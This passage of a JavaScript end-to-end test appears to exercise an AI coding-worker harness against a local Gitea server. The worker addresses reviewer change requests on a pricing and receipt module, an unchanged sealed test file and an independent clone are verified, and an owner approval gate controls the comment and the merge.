        commit_id: headShaRebasedR1,
        body: "In `src/pricing.js` (`applyPromoDiscount`), at the very start before `if (percentOff === 0) return 0;`, add `if (percentOff < 0 || percentOff > 100) { throw new RangeError('Invalid percentOff'); }`.",
        comments: [
          {
            path: 'src/pricing.js',
            new_position: 3,
            body: "At the very start of applyPromoDiscount (before `if (percentOff === 0) return 0;`), add: `if (percentOff < 0 || percentOff > 100) { throw new RangeError('Invalid percentOff'); }`.",
          },
        ],
      },
    })
    assert.equal(createdReview1.state, 'REQUEST_CHANGES')

    const round2PromptA = assertBlankPrompt(
      `Read all review comments on pull request #${prNumber}, update the production source files to satisfy every requested change without modifying test files, and run the test suite in the sandbox to confirm all tests pass.`,
    )
    const headShaRound2a = await driveBlankReviewAndCommit({
      initialPrompt: round2PromptA,
      priorHeadSha: headShaRebasedR1,
      isSatisfiedOnDisk: () => readFileSync(join(worktreePath, 'src/pricing.js'), 'utf8').includes('RangeError'),
    })
    assert.notEqual(headShaRound2a, headShaRebasedR1, `Round 2A coding-worker must commit revision via git_commit_worktree: ${r2Debug()}`)
    assert.equal(runGitChecked(worktreePath, ['status', '--porcelain']), '', 'Worktree must be clean after Round 2A git_commit_worktree')
    runGitChecked(worktreePath, ['push', 'origin', `HEAD:refs/heads/${prBranchName}`])
    await waitForGiteaPrHead(headShaRound2a)

    // (2b) Independent `reviewer` posts real Gitea REQUEST_CHANGES review #2 with inline comment on src/receipt.js!
    const createdReview2 = await gitea.api(`/repos/${repoSlug}/pulls/${prNumber}/reviews`, {
      method: 'POST',
      auth: 'reviewer',
      body: {
        event: 'REQUEST_CHANGES',
        commit_id: headShaRound2a,
        body: "In `src/receipt.js` (`formatReceipt`, line 8), replace `return lines.join(NL);` with `if (summary.discountCents > 0) { lines.push('PromoApplied: ' + summary.percentOff + '%'); } return lines.join(NL);`.",
        comments: [
          {
            path: 'src/receipt.js',
            new_position: 8,
            body: "In `src/receipt.js` (`formatReceipt`, line 8), replace `return lines.join(NL);` with `if (summary.discountCents > 0) { lines.push('PromoApplied: ' + summary.percentOff + '%'); } return lines.join(NL);`.",
          },
        ],
      },
    })
    assert.equal(createdReview2.state, 'REQUEST_CHANGES')

    const round2PromptB = assertBlankPrompt(
      `Read all review comments on pull request #${prNumber}, update the production source files to satisfy every requested change without modifying test files, and run the test suite in the sandbox to confirm all tests pass.`,
    )
    const headShaRound2 = await driveBlankReviewAndCommit({
      initialPrompt: round2PromptB,
      priorHeadSha: headShaRound2a,
      isSatisfiedOnDisk: () => {
        const txt = readFileSync(join(worktreePath, 'src/receipt.js'), 'utf8')
        return txt.includes('PromoApplied:') && txt.indexOf('PromoApplied:') < txt.indexOf('return lines.join')
      },
    })
    assert.notEqual(headShaRound2, headShaRound2a, `Round 2B coding-worker must commit revision via git_commit_worktree: ${r2Debug()}`)
    assert.equal(runGitChecked(worktreePath, ['status', '--porcelain']), '', 'Worktree must be clean after Round 2B git_commit_worktree')

    const round2Tools = [...new Set(r2SessionIds.flatMap((sid) => collectSessionToolNames(r2Run.runId, sid)))]
    assert.ok(round2Tools.includes('git_sync_branch'), `Round 2 coding-worker must call git_sync_branch: ${r2Debug()}`)
    assert.ok(round2Tools.includes('forge_read_pr_reviews'), `Round 2 coding-worker must call forge_read_pr_reviews: ${r2Debug()}`)
    assert.ok(round2Tools.includes('file_edit'), `Round 2 coding-worker must call file_edit: ${r2Debug()}`)
    assert.ok(round2Tools.includes('run_in_sandbox'), `Round 2 coding-worker must call run_in_sandbox: ${r2Debug()}`)
    assert.ok(round2Tools.includes('git_commit_worktree'), `Round 2 coding-worker must call git_commit_worktree: ${r2Debug()}`)

    runGitChecked(worktreePath, ['push', 'origin', `HEAD:refs/heads/${prBranchName}`])
    await waitForGiteaPrHead(headShaRound2)

    const changedFilesAcrossPr = runGitChecked(worktreePath, ['diff', '--name-only', `${concurrentMainSha}..${headShaRound2}`])
    assert.ok(changedFilesAcrossPr.includes('src/pricing.js'), 'Final PR diff must include src/pricing.js')
    assert.ok(changedFilesAcrossPr.includes('src/receipt.js'), 'Final PR diff must include src/receipt.js')

    // Post R3-approved pr_comment bound to revised headShaRound2 via live daemon.outboundGate()!
    const commentDraft = await gate.createDraftAsync({
      owner,
      initiatedBy: 'owner',
      project: 'coding',
      sourceRef: 'm9:gitea:pr_comment',
      target: 'ref:git/gitea/conversation/checkout_service_pr',
      targetKind: 'group',
      sendChannel: 'github_pr',
      actionIntent: {
        channel: 'github_pr',
        kind: 'pr_comment',
        target: repoSlug,
        payload: {
          number: prNumber,
          expectedHeadSha: headShaRound2,
          body: `Rebased onto concurrent main (${concurrentMainSha.slice(0, 8)}) and addressed both inline review comments at ${headShaRound2.slice(0, 8)}.`,
        },
        redLines: ['git_push_or_mr'],
      },
      op: { kind: 'send', text: `Post review follow-up comment on PR #${prNumber}` },
      knowledgeRevisions: [],
      audience: ['ref:git/gitea/participant/reviewer'],
      grantVersion: 'local-v1',
    })
    const commentOutcome = await gate.approveAndSubmit(owner, commentDraft.idempotencyKey, {
      draftRevision: commentDraft.draftRevision,
      knowledgeRevisions: commentDraft.knowledgeRevisions,
      audience: commentDraft.audience,
      grantVersion: commentDraft.grantVersion,
      acknowledgedRedLines: true,
    })
    assert.equal(commentOutcome.state, 'confirmed')

    // 9e. Independent Fresh Git Clone Oracle in brand-new temp dir!
    const oracleDir = join(m9Dir, 'independent-oracle-clone')
    runGitChecked(m9Dir, ['clone', `${gitea.origin}/${repoSlug}.git`, oracleDir])
    runGitChecked(oracleDir, ['fetch', 'origin', prBranchName])
    runGitChecked(oracleDir, ['checkout', headShaRound2])

    const oracleHead = runGitChecked(oracleDir, ['rev-parse', 'HEAD'])
    assert.equal(oracleHead, headShaRound2)
    const oracleAncestor = spawnSync('git', ['merge-base', '--is-ancestor', concurrentMainSha, 'HEAD'], {
      cwd: oracleDir,
    })
    assert.equal(oracleAncestor.status, 0, 'Oracle verifies concurrent main commit is preserved in PR ancestry')

    const oracleTestSha256 = sha256Text(readFileSync(join(oracleDir, 'test/checkout.test.js'), 'utf8'))
    assert.equal(oracleTestSha256, sealedTestSha256, 'Sealed test file SHA-256 must be 100% unmodified')

    const oracleNodeTest = spawnSync(process.execPath, ['--test'], {
      cwd: oracleDir,
      encoding: 'utf8',
      timeout: 15000,
    })
    assert.equal(oracleNodeTest.status, 0, `Independent oracle node --test failed:\n${oracleNodeTest.stderr}\n${oracleNodeTest.stdout}`)

    const oracleReviewProbe = spawnSync(
      process.execPath,
      [
        '--input-type=module',
        '-e',
        [
          "import assert from 'node:assert/strict';",
          "import { applyPromoDiscount, calculateCheckout } from './src/pricing.js';",
          "import { formatReceipt } from './src/receipt.js';",
          'assert.throws(() => applyPromoDiscount(1000, -5), RangeError);',
          'assert.throws(() => applyPromoDiscount(1000, 120), RangeError);',
          'const s = calculateCheckout([{ priceCents: 2000, qty: 1 }], 15);',
          'const r = formatReceipt(s);',
          "assert.ok(r.includes('PromoApplied: 15%'), 'Missing PromoApplied line in: ' + r);",
          "console.log('ORACLE_REVIEW_ASSERTIONS_OK');",
        ].join('\n'),
      ],
      { cwd: oracleDir, encoding: 'utf8', timeout: 10000 },
    )
    assert.equal(
      oracleReviewProbe.status,
      0,
      `Oracle Round 2 review assertions failed:\n${oracleReviewProbe.stderr}\n${oracleReviewProbe.stdout}\nsrc/receipt.js:\n${readFileSync(join(oracleDir, 'src/receipt.js'), 'utf8')}`,
    )

    // Reviewer posts real APPROVED review bound to headShaRound2, then R3-gated merge_pr via live daemon.outboundGate()!
    const finalReview = await gitea.api(`/repos/${repoSlug}/pulls/${prNumber}/reviews`, {
      method: 'POST',
      auth: 'reviewer',
      body: {
        event: 'APPROVED',
        commit_id: headShaRound2,
        body: 'Independent oracle verified tests, bounds check, receipt formatting, and clean rebase.',
      },
    })
    assert.equal(finalReview.state, 'APPROVED')

    const mergeDraft = await gate.createDraftAsync({
      owner,
      initiatedBy: 'owner',
      project: 'coding',
      sourceRef: 'm9:gitea:merge_pr',
      target: 'ref:git/gitea/conversation/checkout_service_pr',
      targetKind: 'group',
      sendChannel: 'github_pr',
      actionIntent: {
        channel: 'github_pr',
        kind: 'merge_pr',
        target: repoSlug,
        payload: {
          number: prNumber,
          expectedHeadSha: headShaRound2,
          method: 'merge',
        },
        redLines: ['git_push_or_mr'],
      },
      op: { kind: 'send', text: `Merge approved PR #${prNumber}` },
      knowledgeRevisions: [],
      audience: ['ref:git/gitea/participant/reviewer'],
      grantVersion: 'local-v1',
    })
    const mergeOutcome = await gate.approveAndSubmit(owner, mergeDraft.idempotencyKey, {
      draftRevision: mergeDraft.draftRevision,
      knowledgeRevisions: mergeDraft.knowledgeRevisions,
      audience: mergeDraft.audience,
      grantVersion: mergeDraft.grantVersion,
      acknowledgedRedLines: true,
    })
    assert.equal(mergeOutcome.state, 'confirmed')

    const finalPrRecord = await gitea.api(`/repos/${repoSlug}/pulls/${prNumber}`)
    assert.equal(finalPrRecord.merged, true, 'Gitea HTTP API must confirm merged === true')

    return {
      passed: true,
      executionEngine: 'HarnessEngine (daemon.harness().startRun + spawn coding-worker)',
      repo: repoSlug,
      issueNumber: createdIssue.number,
      issueUrl: createdIssue.html_url,
      harnessRound1SessionId: activeR1.sessionId,
      harnessWorktreePath: worktreePath,
      sealedTestGuardBlockedReason: sealedGuardError,
      sealedTestSha256Preserved: oracleTestSha256 === sealedTestSha256,
      round1ToolsExecuted: round1Tools,
      headShaRound1,
      prNumber,
      prUrl,
      concurrentMainSha,
      requestChangesReviewId: createdReview1.id,
      requestChangesReviewIds: [createdReview1.id, createdReview2.id],
      inlineReviewPaths: ['src/pricing.js', 'src/receipt.js'],
      blankPromptsVerified: true,
      workerPromptsSent: sentWorkerPrompts,
      harnessRound2SessionIds: r2SessionIds,
      round2ToolsExecuted: [...new Set(round2Tools)],
      headShaRound2,
      commentReceipt: commentOutcome.receipt,
      approvedReviewId: finalReview.id,
      mergedConfirmedByGiteaApi: finalPrRecord.merged,
      mergeCommitSha: finalPrRecord.merge_commit_sha,
    }
  } finally {
    if (prevAuthEnv === undefined) delete process.env.SUPAMEC_GITEA_AUTHORIZATION
    else process.env.SUPAMEC_GITEA_AUTHORIZATION = prevAuthEnv
    await daemon.stop()
  }
}
